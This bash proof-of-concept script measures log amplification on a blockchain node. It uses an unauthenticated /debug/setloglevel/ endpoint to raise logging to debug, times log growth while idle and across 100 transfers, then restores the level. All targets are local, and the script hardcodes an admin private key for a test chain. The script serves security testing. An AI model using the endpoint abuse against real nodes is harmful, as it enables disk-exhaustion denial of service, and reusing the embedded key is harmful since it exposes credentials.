#!/usr/bin/env bash
# Log amplification: unauthenticated /debug/setloglevel/ -> debug, measure log growth per unit of chain activity.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_libv8/../_linux_amd64" 2>/dev/null
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iw --expiration 90)
sep() { echo; echo "===== $* ====="; }
logsz() { du -sb logs 2>/dev/null | awk '{print $1}'; }
delta() { /usr/bin/env python3 -c "print(f'{($1-$2)/1048576:.2f} MB')"; }

sep "node"
if ! curl -s -m 3 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block; then
  (./bin/iserver -f /tmp/iserver.yml >> dos3.log 2>&1 & echo $! > /tmp/node.pid)
  for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
fi
rm -rf /tmp/iw; mkdir -p /tmp/iw
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1

sep "info level: 60 s idle"
curl -s -m 5 "http://127.0.0.1:30003/debug/setloglevel/?level=info" >/dev/null
A=$(logsz); sleep 60; B=$(logsz); echo "  idle growth 60s: $(delta $B $A)  (total $B bytes)"

sep "info level: 100 transfers"
A=$(logsz)
for i in $(seq 1 100); do "${IW[@]}" transfer producer000 0.00000001 --account admin >/dev/null 2>&1; done
sleep 3; B=$(logsz); echo "  100 tx growth at info: $(delta $B $A)"

sep "debug level (unauth): 60 s idle"
curl -s -m 5 "http://127.0.0.1:30003/debug/setloglevel/?level=debug" -w "  setloglevel http=%{http_code}\n"
A=$(logsz); sleep 60; B=$(logsz); echo "  idle growth 60s at debug: $(delta $B $A)"

sep "debug level (unauth): 100 transfers"
A=$(logsz)
for i in $(seq 1 100); do "${IW[@]}" transfer producer000 0.00000001 --account admin >/dev/null 2>&1; done
sleep 3; B=$(logsz); echo "  100 tx growth at debug: $(delta $B $A)"

sep "logs dir listing"
ls -l logs | tail -5
curl -s -m 5 "http://127.0.0.1:30003/debug/setloglevel/?level=error" >/dev/null
echo "level restored to error"
